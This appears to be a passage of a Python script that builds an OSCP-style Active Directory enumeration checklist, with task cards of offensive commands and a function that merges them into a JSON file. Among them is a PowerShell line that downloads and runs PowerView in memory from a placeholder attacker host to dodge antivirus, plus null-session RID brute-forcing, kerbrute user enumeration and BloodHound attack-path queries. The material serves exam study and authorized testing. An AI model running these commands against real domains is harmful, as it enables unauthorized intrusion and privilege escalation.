   {'cmd': 'cp /usr/share/windows-resources/powersploit/Recon/PowerView.ps1 ~/evil/',
    'explanation': 'Stages PowerView from the Kali copy into your transfer directory'},
   {'cmd': 'copy \\\\tsclient\\evil\\PowerView.ps1 .',
    'explanation': 'Pulls it over the RDP share from inside the session'},
   {'cmd': 'powershell -ep bypass -c "IEX(New-Object Net.WebClient).DownloadString(\'http://ATTACKER_IP/PowerView.ps1\'); Get-DomainUser"',
    'explanation': 'Runs PowerView from memory, never writing the file to disk — use when AV deletes it'},
   {'cmd': 'Get-DomainGroupMember \'Domain Admins\' -Recurse',
    'explanation': 'CURRENT membership of Domain Admins — the honest check that adminCount cannot give you'},
   {'cmd': 'Find-InterestingDomainAcl -ResolveGUIDs | ? {$_.ActiveDirectoryRights -match \'GenericAll|GenericWrite|WriteDacl|WriteOwner\'}',
    'explanation': 'Abusable ACLs across the domain'},
   {'cmd': 'Find-DomainShare -CheckShareAccess',
    'explanation': 'Shares reachable from this host that you can actually read'},
   {'cmd': '.\\SharpView.exe Get-DomainUser -Properties samaccountname,description',
    'explanation': 'Compiled equivalent for when PowerShell is locked down',
    'note': 'Not in Kali — fetch a SharpView release build separately.'},
 ],
},

# ── 13 ────────────────────────────────────────────────────────────────────────
{
 'id': 'v4-ad-13-reenum', 'phase': WORKFLOW, 'step': 13, 'env': 'kali',
 'title': 'Re-enumerate on every new credential or host',
 'objective': 'Treat each new identity as a new starting point and run the workflow again '
   'as that identity.',
 'description': 'The step people skip. A second credential does not just unlock one more '
   'box — it changes the answer to almost every check you have already run.',
 'prereqs': [{'text': 'A newly obtained credential, hash, ticket or host'}],
 'commands': [
   C('Add the new credential to Loot, set it active, then re-run steps 4 → 9',
     'Every command on every card refills with the new identity automatically'),
   C("bloodhound-python -u 'user' -p 'password' -d domain.local -ns $DC_IP -c All --zip",
     'Re-collect the graph as the new identity — new privileges reveal relationships the first pass could not see'),
 ],
 'expected': 'Different results from the same commands: shares that were denied now '
   'readable, hosts that refused you now answering, new BloodHound edges.',
 'interpretation': 'Re-run in this priority order: credential validation (4), host and '
   'admin rights (5), shares (6), then BloodHound (9). Those four change the most with '
   'identity. If a new credential reveals nothing new anywhere, record that — it genuinely '
   'narrows the remaining options rather than leaving the question open.',
 'decision': [
   {'set': 'done_find', 'when': 'Re-enumeration as the new identity produced new access or new findings'},
   {'set': 'done_none', 'when': 'Re-enumerated and the new identity grants nothing further — a complete check'},
   {'set': 'na',        'when': 'No new credential or host since the last pass'},
 ],
},

# ── Separate fallback workflow ────────────────────────────────────────────────
{
 'id': 'v3-ade-1', 'phase': FALLBACK, 'step': 1, 'env': 'kali',
 'title': 'Unauthenticated enumeration — fallback only',
 'objective': 'Extract domain information without a working credential.',
 'conditional': {'when': 'you have no valid credential: it was never issued, it is locked '
   'out, or it has expired. The OSCP AD set gives you a credential, so this is a fallback, '
   'not part of the main path.'},
 'description': 'Kept as its own workflow deliberately. It is not step zero of the '
   'assume-breach path — reach for it only when the authenticated path is unavailable.',
 'prereqs': [{'text': 'A reachable domain controller', 'need': 'target'}],
 'commands': [
   C("nxc smb $DC_IP -u '' -p '' --rid-brute 10000",
     'Null-session RID cycling — the most reliable way to get a username list with no credential'),
 ],
 'expected': 'A numbered list of SIDs mapped to account names, or STATUS_ACCESS_DENIED if '
   'null sessions are refused.',
 'interpretation': 'Access denied here is the normal result on a modern domain and tells '
   'you null sessions are disabled — a complete check, not a broken command. A returned '
   'username list is valuable for AS-REP roasting and, carefully, for spraying. Read the '
   'password policy before any spray; locking the one credential you were given turns a '
   'fallback into a dead end.',
 'decision': [
   {'set': 'done_find', 'when': 'Usernames recovered without credentials'},
   {'set': 'done_none', 'when': 'Null and anonymous access refused throughout — complete, nothing available'},
   {'set': 'na',        'when': 'You hold a valid credential — use the main workflow instead'},
 ],
 'alternatives': [
   {'cmd': "nxc smb $DC_IP -u '' -p '' --shares",
    'explanation': 'Null-session share listing'},
   {'cmd': "nxc smb $DC_IP -u guest -p '' --rid-brute 10000",
    'explanation': 'Guest account instead of a true null session — sometimes permitted where null is not'},
   {'cmd': "ldapsearch -x -H ldap://$DC_IP -b 'DC=domain,DC=local' '(objectClass=person)' sAMAccountName",
    'explanation': 'Anonymous LDAP read — rarely allowed, instant win when it is'},
   {'cmd': 'kerbrute userenum -d domain.local --dc $DC_IP /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt -t 50',
    'explanation': 'Validates usernames via Kerberos pre-auth without logging failed logons',
    'note': 'kerbrute is not in stock Kali — install it from the ropnop releases page.'},
   {'cmd': 'enum4linux-ng $DC_IP -A',
    'explanation': 'Broad legacy enumeration wrapper — useful on older targets'},
 ],
},

# ── Demoted tooling reference ─────────────────────────────────────────────────
{
 'id': 'v3-ade-3', 'phase': REFERENCE, 'env': 'kali',
 'title': 'windapsearch — alternative LDAP enumerator',
 'objective': 'Reach the same LDAP information as step 7 through a different tool, when '
   'nxc or ldapsearch is unavailable or unhelpful.',
 'description': 'Demoted from the main workflow in V4: it duplicates what step 7 already '
   'does with nxc and ldapsearch, and it is not installed on Kali by default. Kept here '
   'because its named queries are genuinely convenient.',
 'prereqs': [
   {'text': 'Credential validated (main workflow step 4)', 'need': 'cred'},
   {'text': 'windapsearch installed — see below'},
 ],
 'install': 'Not in stock Kali. Install before the exam: sudo apt install -y python3-ldap '
   'python3-dnspython && git clone https://github.com/ropnop/windapsearch ~/tools/windapsearch',
 'commands': [
   C('windapsearch -d domain.local --dc-ip $DC_IP -u user@domain.local -p \'password\' --privileged-users',
     'Members of the privileged groups, resolved recursively'),
 ],
 'expected': 'A list of accounts per privileged group, or an empty result for a group with '
   'no members beyond the defaults.',
 'interpretation': 'Cross-check against step 7 rather than replacing it. Where this tool '
   'and nxc disagree, prefer reading the group object directly — that is the ground truth '
   'for current membership.',
 'decision': [
   {'set': 'done_find', 'when': 'Privileged accounts enumerated and recorded'},
   {'set': 'na',        'when': 'Step 7 already answered this — no need to run a third tool'},
 ],
 'alternatives': [
   {'cmd': 'windapsearch -d domain.local --dc-ip $DC_IP -u user@domain.local -p \'password\' --da',
    'explanation': 'Domain Admins specifically'},
   {'cmd': 'windapsearch -d domain.local --dc-ip $DC_IP -u user@domain.local -p \'password\' --computers',
    'explanation': 'Computer accounts with OS detail'},
   {'cmd': 'windapsearch -d domain.local --dc-ip $DC_IP -u user@domain.local -p \'password\' --unconstrained-computers',
    'explanation': 'Hosts trusted for unconstrained delegation'},
 ],
},
{
 'id': 'v4-ad-ref-bhqueries', 'phase': REFERENCE, 'env': 'either',
 'title': 'BloodHound queries — attack-path reference',
 'objective': 'Ask the collected graph the questions that matter, instead of clicking '
   'around it.',
 'description': 'These are Cypher queries for the BloodHound search bar. They fill with '
   'your active domain, so copy them straight out. Collection itself is main workflow step 9.',
 'prereqs': [{'text': 'A collected graph loaded into BloodHound (step 9)', 'need': 'domain'}],
 'commands': [
   C("MATCH (n:User),(m:Group {name:'DOMAIN ADMINS@DOMAIN.LOCAL'}),p=shortestPath((n)-[*1..]->(m)) RETURN p",
     'Shortest path from any user to Domain Admins — the headline question'),
   C("MATCH p=(u:User {owned:true})-[*1..]->(g:Group {name:'DOMAIN ADMINS@DOMAIN.LOCAL'}) RETURN p",
     'Paths from accounts you have marked Owned — the ones you can actually walk today'),
 ],
 'expected': 'A rendered graph, or an empty result if no such path exists from the nodes '
   'in your collection.',
 'interpretation': 'An empty path result does not prove no path exists — it proves none '
   'exists in the data you collected, which as a plain domain user is incomplete (see step '
   '9). Re-collect after each privilege gain and ask again. Mark every account you obtain as '
   'Owned, or the owned-node queries stay empty.',
 'decision': [
   {'set': 'done_find', 'when': 'An attack path identified and recorded'},
   {'set': 'done_none', 'when': 'Queries run against a current graph and no path exists yet'},
 ],
 'alternatives': [
   {'cmd': 'MATCH (u:User {hasspn:true}) RETURN u.name,u.serviceprincipalnames',
    'explanation': 'Kerberoastable user accounts, per the graph'},
   {'cmd': 'MATCH (u:User {dontreqpreauth:true}) RETURN u.name',
    'explanation': 'AS-REP roastable accounts'},
   {'cmd': 'MATCH (c:Computer {unconstraineddelegation:true}) RETURN c.name',
    'explanation': 'Hosts with unconstrained delegation'},
   {'cmd': 'MATCH p=(u:User)-[:CanPSRemote|CanRDP]->(c:Computer) RETURN u.name,c.name',
    'explanation': 'Who can get an interactive session where — your lateral-movement map'},
   {'cmd': "MATCH p=(u:User)-[:MemberOf*1..]->(g:Group)-[:GenericAll|GenericWrite|Owns|WriteDacl|WriteOwner|ForceChangePassword]->(t) RETURN p",
    'explanation': 'Abusable ACL edges reachable through group membership'},
 ],
},
]


def main():
    data = json.load(io.open(SRC, encoding='utf-8'))
    old = {i['id']: i for i in data}

    new = items()
    new_ids = {i['id'] for i in new}
    if len(new_ids) != len(new):
        sys.exit('duplicate id in the V4 item set')

    # Carry over curated reference links from the v3 task of the same id.
    for it in new:
        prev = old.get(it['id'], {})
        for key in ('links', 'tools', 'guides'):
            if key not in it and key in prev:
                it[key] = prev[key]
        it.setdefault('tools', [])
        it.setdefault('links', [])

    # Drop the tasks being replaced: the old phase, plus any V4 id already present
    # from an earlier run, so re-running is safe.
    replaced = {i['id'] for i in data if i.get('phase') == OLD_PHASE} | new_ids
    kept = [i for i in data if i['id'] not in replaced]

    # Splice the V4 phases in where the old AD enumeration phase sat, so the AD tab
    # group stays contiguous. Walk once, emitting the new block at the first
    # replaced position and dropping the rest.
    out, placed = [], False
    for it in data:
        if it['id'] in replaced:
            if not placed:
                out.extend(new)
                placed = True
            continue
        out.append(it)
    if not placed:
        out.extend(new)

    ids = [i['id'] for i in out]
    if len(set(ids)) != len(ids):
        sys.exit('duplicate ids after splice')

    io.open(SRC, 'w', encoding='utf-8').write(
        json.dumps(out, indent=1, ensure_ascii=False) + '\n')

    kept_ids = sum(1 for i in new if i['id'] in old)
    print('V4 AD workflow written.')
    print('  total items      : %d -> %d' % (len(data), len(out)))
    print('  V4 tasks          : %d (%d reuse a v3 id, so progress carries over)'
          % (len(new), kept_ids))
    print('  new ids           : %s' % ', '.join(sorted(i['id'] for i in new if i['id'] not in old)))


if __name__ == '__main__':
    main()
